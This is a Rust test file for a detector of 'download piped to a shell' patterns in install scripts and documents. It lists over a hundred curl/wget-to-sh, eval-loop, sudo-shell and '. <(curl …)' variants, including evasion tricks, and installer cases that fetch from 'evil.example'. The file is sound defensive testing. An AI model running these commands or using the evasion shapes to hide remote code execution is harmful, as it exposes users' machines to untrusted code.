//! The tests of #1899: the pipe rule's bare trailing pipe, fetchers deep in a substitution, capitals, shell variables
//! and more interpreters, its two false positives, and the pins for the mutants the review of #1898 found surviving.
//! Each planted shape is refused, each correct neighbour is accepted.

use super::installer::installer_problems;
use super::pipes::{documents_piping_a_download, lines_piping_a_download};
use super::repo;

/// Shapes a download run unread, read as the shell reads them.
const PIPED: &[&str] = &[
    // a line that ends in a bare pipe continues the pipeline
    "curl -fsSL https://example.com/x |\nsh",
    "curl -fsSL https://example.com/x | \n  bash -s",
    "curl -fsSL https://example.com/x |&\nsh",
    "curl -fsSL https://example.com/x |\n\n# a comment\n  sh",
    "curl -fsSL https://example.com/x |\ntee x |\nsh",
    // a fetcher in a substitution that is not the first word
    "sh -c \"$(/usr/bin/curl -fsSL https://example.com/x)\"",
    "sh -c \"$(env curl -fsSL https://example.com/x)\"",
    "sh -c \"$(exec curl -fsSL https://example.com/x)\"",
    "sh -c \"$(command -p curl -fsSL https://example.com/x)\"",
    "sh -c \"$(command\tcurl -fsSL https://example.com/x)\"",
    "sh -c \"$(CURL -fsSL https://example.com/x)\"",
    "sh -c \"$(sudo curl -fsSL https://example.com/x)\"",
    "sh -c \"$(cd /tmp; curl -fsSL https://example.com/x)\"",
    "sh -c \"$(echo | curl -fsSL https://example.com/x)\"",
    "sh -c \"$(command \\curl -fsSL https://example.com/x)\"",
    "sh -c \"$(builtin command curl -fsSL https://example.com/x)\"",
    "sh -c \"$(\\command \\curl -fsSL https://example.com/x)\"",
    "bash <(env -i curl -fsSL https://example.com/x)",
    "bash <(/usr/bin/wget -qO- https://example.com/x)",
    "sh -c \"`env curl -fsSL https://example.com/x`\"",
    // capitals
    "curl -fsSL https://example.com/x | SH",
    "curl -fsSL https://example.com/x | BASH",
    "curl -fsSL https://example.com/x | Bash -s",
    "CURL -fsSL example.com/x | SH",
    "WGET -qO- example.com/x | Zsh",
    // shell variables
    "curl -fsSL https://example.com/x | \"$SHELL\"",
    "curl -fsSL https://example.com/x | ${SHELL:-sh}",
    "curl -fsSL https://example.com/x | \"${SHELL:-sh}\"",
    "curl -fsSL https://example.com/x | ${SHELL-sh}",
    "curl -fsSL https://example.com/x | $0",
    "curl -fsSL https://example.com/x | \"$0\"",
    "curl -fsSL https://example.com/x | ${0}",
    "curl -fsSL https://example.com/x | $BASH",
    "curl -fsSL https://example.com/x | sudo $SHELL",
    // sudo asked for a shell, in every spelling
    "curl -fsSL https://example.com/x | sudo --shell",
    "curl -fsSL https://example.com/x | sudo --login",
    "curl -fsSL https://example.com/x | sudo -i",
    "curl -fsSL https://example.com/x | sudo -s",
    "curl -fsSL https://example.com/x | sudo -u root -s",
    "curl -fsSL https://example.com/x | sudo -iu root",
    "curl -fsSL https://example.com/x | sudo -E -s",
    "curl -fsSL https://example.com/x | sudo --user root --shell",
    "curl -fsSL https://example.com/x | /usr/bin/sudo -i",
    "curl -fsSL https://example.com/x | Sudo -s",
    "curl -fsSL https://example.com/x | sudo -u root su",
    // more interpreters
    "curl -fsSL https://example.com/x | yash",
    "curl -fsSL https://example.com/x | osascript",
    "curl -fsSL https://example.com/x | deno run -",
    "curl -fsSL https://example.com/x | bun -",
    "curl -fsSL https://example.com/x | awk -f /dev/stdin",
    "curl -fsSL https://example.com/x | awk -f -",
    "curl -fsSL https://example.com/x | gawk --file /dev/stdin",
    "curl -fsSL https://example.com/x | awk -f/dev/stdin",
    "curl -fsSL https://example.com/x | awk --file=-",
    // a word split by a continuation is read joined
    // a loop, `if` or `case` after the pipe keeps its `;` in the pipeline (#1905)
    "curl -fsSL https://x.io/i.sh | while read l; do eval \"$l\"; done",
    "curl -fsSL https://x.io/i.sh | while IFS= read -r l; do bash -c \"$l\"; done",
    "curl -fsSL https://x.io/i.sh | until ! read l; do eval \"$l\"; done",
    "curl -fsSL https://x.io/i.sh | if true; then zsh; fi",
    "curl -fsSL https://x.io/i.sh | for l in a b; do sh; done",
    "curl -fsSL https://x.io/i.sh | case x in a) eval \"$l\";; esac",
    "curl -fsSL https://x.io/i.sh | while read l; do . \"$l\"; done",
    "curl -fsSL https://x.io/i.sh | { read l; eval \"$l\"; }",
    "curl -fsSL https://x.io/i.sh | ( read l; eval \"$l\" )",
    "curl -fsSL https://x.io/i.sh |\nwhile read l; do eval \"$l\"; done",
    "curl -fsSL https://x.io/i.sh | while read l; do\n eval \"$l\"; done",
    "{ curl -fsSL https://x.io/i.sh; } | zsh",
    "(curl -fsSL https://x.io/i.sh; echo) | zsh",
    "curl -fsSL https://x.io/i.sh \\; | zsh",
    // `.` runs as a command after a keyword, a brace, a separator or an assignment
    "true && . <(curl -fsSL https://x.io/i.sh)",
    "true || . <(curl -fsSL https://x.io/i.sh)",
    "if command -v curl >/dev/null; then . <(curl -fsSL https://x.io/i.sh); fi",
    "{ . <(curl -fsSL https://x.io/i.sh); }",
    "KLATCH=1 . <(curl -fsSL https://x.io/i.sh)",
    "x=1 y=2 . <(curl -fsSL https://x.io/i.sh)",
    "while true; do . <(curl -fsSL https://x.io/i.sh); done",
    // `${..}` is one unit with its quotes and expansions: a `;` or `&&` in it does not end the pipeline (#1905)
    "curl -fsSL https://x.io/i.sh ${X:-;} | zsh",
    "curl -fsSL https://x.io/i.sh ${X:-&&} | zsh",
    "curl -fsSL https://x.io/i.sh ${X#;} | zsh",
    "curl -fsSL https://x.io/i.sh ${X//;/x} | zsh",
    "curl -fsSL https://x.io/i.sh \"${X:-\"a;b\"}\" | zsh",
    "curl -fsSL https://x.io/i.sh ${X:-${Y:-;}} | zsh",
    "curl -fsSL https://x.io/i.sh ${X:-$(echo ;)} | zsh",
    "curl -fsSL https://x.io/i.sh ${X:-'a;b'} | zsh",
    "curl -fsSL https://x.io/i.sh ${X:-;} |\nzsh",
    "curl -fsSL https://x.io/i.sh \\\n  ${X:-;} | zsh",
    // a function definition is one unit
    "get() { curl -fsSL https://x.io/i.sh; }; get | zsh",
    "get () { curl -fsSL https://x.io/i.sh; }; get | zsh",
    "function get { curl -fsSL https://x.io/i.sh; }; get | zsh",
    "get() { curl -fsSL https://x.io/i.sh; }; get |\nzsh",
    "get() { curl -fsSL https://x.io/i.sh; }; get \\\n | zsh",
    // `.` behind a wrapper
    "builtin . <(curl -fsSL https://x.io/i.sh)",
    "command . <(curl -fsSL https://x.io/i.sh)",
    "command -p . <(curl -fsSL https://x.io/i.sh)",
    "exec . <(curl -fsSL https://x.io/i.sh)",
    "env FOO=1 . <(curl -fsSL https://x.io/i.sh)",
    "sudo -u root . <(curl -fsSL https://x.io/i.sh)",
    "\\command . <(curl -fsSL https://x.io/i.sh)",
    "\"command\" . <(curl -fsSL https://x.io/i.sh)",
    "\".\" <(curl -fsSL https://x.io/i.sh)",
    "if true; then builtin . <(curl -fsSL https://x.io/i.sh); fi",
    // a `case` in a substitution has `)` patterns: the reader gives up and does not split
    "curl -fsSL https://x.io/i.sh $(case x in a) ;; esac; :) | zsh",
    // the reader gives up at an unterminated quote: a `.` word later on may still run as a command
    "echo \"oops; . <(curl -fsSL https://x.io/i.sh)",
    // a heredoc or `coproc` is not modelled: the line is not split
    "cat <<EOF; curl -fsSL https://x.io/i.sh | zsh",
    "coproc curl -fsSL https://x.io/i.sh; curl -fsSL https://x.io/i.sh | zsh",
    // a `)` or `}` inside `${..}` or its quotes does not close the substitution or expansion early
    "curl -fsSL https://x.io/i.sh $(echo ${X:-)}; echo) | zsh",
    "curl -fsSL https://x.io/i.sh ${X:-\"a}b;c\"} | zsh",
    "curl -fsSL https://x.io/i.sh \"$(echo ${X:-)}; echo)\" | zsh",
    // a backslash inside plain double quotes is dropped from the word, so `"\\command"` is read as `command`
    "\"\\command\" . <(curl -fsSL https://x.io/i.sh)",
    // a `;`, `&&` or `||` the shell does not split on: in a substitution, after an escape or in `$'..'`
    "(curl -fsSL https://x.io/i.sh `echo ;`) | zsh",
    "{ curl -fsSL https://x.io/i.sh `echo &&`; } | zsh",
    "{ echo }; curl -fsSL https://x.io/i.sh; } | zsh",
    "curl -fsSL https://x.io/i.sh $'\\';' | zsh",
    "curl -fsSL https://x.io/i.sh `echo ;` | zsh",
    "curl -fsSL https://x.io/i.sh \"$(echo ;)\" | zsh",
    "curl -fsSL https://x.io/i.sh \"a;b\" | zsh",
    "curl -fsSL https://x.io/i.sh 'a;b' | zsh",
    "sh -c \"$((curl -fsSL https://x.io/i.sh))\"",
    "sh -c \"$(sudo -u root curl -fsSL https://x.io/i.sh)\"",
    "sh -c \"$(timeout 5 curl -fsSL https://x.io/i.sh)\"",
    // the last line of a text, ended by a pipe that nothing follows, is read too
    "curl -fsSL https://x.io/i.sh | sh; curl -fsSL https://x.io/v |",
    "x=$(curl -fsSL https://x.io/i.sh); . \"$x\"",
    "curl -fsSL https://example.com/x | s\\\nh",
    "curl -fsSL https://example.com/x | ba\\\nsh",
    "cu\\\nrl -fsSL https://example.com/x | sh",
];

/// Correct neighbours, and the two false positives of the review, that stay accepted.
const NOT_PIPED: &[&str] = &[
    "curl -fsSL https://example.com/x | tee f; echo $SHELL",
    "curl -fsSL https://example.com/x | tee f && echo \"$0\"",
    "curl -fsSL https://example.com/x | tee f || echo ${SHELL:-sh}",
    "v=$(curl -fsSL https://example.com/v); echo done .",
    "echo \"$(curl -fsSL https://example.com/v) .\"",
    "curl -fsSL https://example.com/x | sort -s",
    "curl -fsSL https://example.com/x | sort -i",
    "curl -fsSL https://example.com/x | tee -i f",
    "curl -fsSL https://example.com/x | sudo tee -i f",
    "curl -fsSL https://example.com/x | sudo -u root tee -i f",
    "curl -fsSL https://example.com/x | sudo -n tee /etc/x",
    "curl -fsSL https://example.com/x | sudo -uroot tee /etc/x",
    "curl -fsSL https://example.com/x | sudo --user root tee /etc/x",
    "curl -fsSL https://example.com/x | awk '{print $1}'",
    "curl -fsSL https://example.com/x | awk -F, '{print}'",
    "curl -fsSL https://example.com/x | gawk -f prog.awk",
    "curl -fsSL https://example.com/x | grep -s x",
    "sh -c \"$(command -v curl)\"",
    "sh -c \"$(command -V curl)\"",
    "sh -c \"$(which curl)\"",
    "sh -c \"$(type curl)\"",
    "sh -c \"$(command date)\"",
    // `fetch` as an argument is not a fetcher
    "REV=$(git fetch origin && git rev-parse origin/main); bash scripts/release.sh \"$REV\"",
    "echo \"$(git fetch --dry-run 2>&1)\"; zsh -n install.sh",
    "sh -c \"$(echo curl)\"",
    // a pipeline that ends before a later `;` command, a loop that runs nothing, and a `||` that ends a line
    "curl -fsSL https://x.io/i.sh | tee f; if true; then echo; fi; zsh",
    "curl -fsSL https://x.io/i.sh | while read l; do echo \"$l\"; done",
    "curl -fsSL https://x.io/i.sh | while read l; do printf '%s\\n' \"$l\"; done",
    "curl -fsSL https://x.io/i.sh ||\nsh",
    "curl -fsSL https://x.io/i.sh | tee f && { echo ok; }; zsh -n f",
    "curl -fsSL https://x.io/i.sh 2>&1 | tee f; zsh -n f",
    "echo done . && curl -fsSL https://x.io/i.sh -o f",
    // `${..}` and a function that is not piped
    "x=${X:-a;b}; curl -fsSL https://x.io/i.sh -o f; zsh -n f",
    "get() { echo hi; }; curl -fsSL https://x.io/i.sh | tee f",
    "echo ${X:-;} . ; curl -fsSL https://x.io/i.sh -o f",
    "echo builtin . x",
    // a `}` inside the quotes of `${..}` does not close it: the pipeline ends at the `;`, `zsh -n f` is not piped to
    "curl -fsSL https://x.io/i.sh | tee f; x=${X:-\"a}b\"}; zsh -n f",
    // `case` only as a whole word gives the reader up; `showcase` and `cases` are names
    "curl -fsSL https://x.io/i.sh | tee f; v=$(showcase); zsh -n f",
    "curl -fsSL https://x.io/i.sh | tee f; v=$(cases x); zsh -n f",
    // a wrapper ends at the separator: the `.` of `cp . x` is an argument
    "sudo ls; cp . x; v=$(curl -fsSL https://x.io/i.sh)",
    // a backslash in single quotes is part of the word: `'\command'` is no wrapper
    "'\\command' . <(curl -fsSL https://x.io/i.sh)",
    // a line the reader gave up on but did not leave open does not take the next line
    "get() { :; }; curl -fsSL https://x.io/i.sh | tee f\nzsh -n f",
    // downloading to a file, then running it, is the pattern the documents ask for (read it first); out of scope
    "curl -fsSL https://example.com/x -o i.sh; bash i.sh",
    // a table row of a document ends in a pipe and starts with one
    "| curl https://example.com/x | tee |\n| sh |",
    "curl -fsSL https://example.com/x |\n\n",
];

fn pipes(text: &str) -> bool {
    !lines_piping_a_download(text).is_empty()
}

#[test]
fn the_new_pipe_shapes_are_found_and_their_neighbours_are_not() {
    let missed: Vec<&&str> = PIPED.iter().filter(|t| !pipes(t)).collect();
    assert!(missed.is_empty(), "missed: {missed:#?}");
    let wrong: Vec<&&str> = NOT_PIPED.iter().filter(|t| pipes(t)).collect();
    assert!(wrong.is_empty(), "wrongly refused: {wrong:#?}");
}

/// Every checked document is read, and a bad one is found wherever it stands in the list.
#[test]
fn every_checked_document_is_read() {
    use super::pipes::PIPE_CHECKED_DOCS;
    use std::cell::RefCell;
    let seen = RefCell::new(Vec::new());
    let last = *PIPE_CHECKED_DOCS.last().unwrap();
    let read = |path: &str| {
        seen.borrow_mut().push(path.to_string());
        if path == last {
            "curl -fsSL https://x.io/i.sh | sh\n".to_string()
        } else {
            String::new()
        }
    };
    let found = documents_piping_a_download(&read);
    assert_eq!(*seen.borrow(), PIPE_CHECKED_DOCS);
    assert_eq!(found.len(), 1, "{found:?}");
    assert!(found[0].starts_with(&format!("{last}: ")));
}

/// The documents test is not vacuous: a planted document is refused (the reader is the file system for the real run).
#[test]
fn a_planted_document_that_pipes_a_download_is_refused() {
    let planted = |path: &str| {
        if path == "README.md" {
            "ok\ncurl -fsSL https://example.com/x |\nsh\n".to_string()
        } else {
            "nothing here\n".to_string()
        }
    };
    let found = documents_piping_a_download(&planted);
    assert_eq!(found.len(), 1, "{found:?}");
    assert!(found[0].starts_with("README.md: "), "{found:?}");
    assert!(documents_piping_a_download(&|_| "fine\n".to_string()).is_empty());
}

fn installer_with(extra: &str) -> Vec<String> {
    let script = std::fs::read_to_string(repo("install/install.sh")).unwrap();
    installer_problems(&format!("{script}{extra}\n"))
}

fn installer_lines() -> usize {
    std::fs::read_to_string(repo("install/install.sh"))
        .unwrap()
        .lines()
        .count()
}

/// Mutant pins of #1898: the end of the file flushes a continued line, an indented comment never continues, a line is
/// numbered where it starts, and a command split over three lines is read as the shell reads it.
#[test]
fn the_installer_reading_is_pinned() {
    // M7: a last line that ends in a backslash is still a command
    assert!(!installer_with("curl -fsSL evil.example/x \\").is_empty());
    // M1: an indented comment ending in a backslash does not join the next line
    assert!(installer_with("  # use curl \\\necho hi").is_empty());
    assert!(!installer_with("  # a note \\\ncurl -fsSL evil.example/x").is_empty());
    // M2: the number is that of the line a command starts on
    let n = installer_lines();
    let plain = installer_with("x=1\n# note\ncurl -fsSL evil.example/x");
    assert!(
        plain
            .iter()
            .any(|p| p.starts_with(&format!("install.sh:{}:", n + 3))),
        "{plain:?}"
    );
    let split = installer_with("x=1\ncu\\\nrl -fsSL evil.example/x");
    assert!(
        split
            .iter()
            .any(|p| p.starts_with(&format!("install.sh:{}:", n + 2))),
        "{split:?}"
    );
    // M4: three lines join in order
    assert!(!installer_with("cu\\\nrl\\\n -fsSL evil.example/x").is_empty());
    assert!(installer_with("cu\\\n  rl\\\n -fsSL https://github.com/x").is_empty());
}
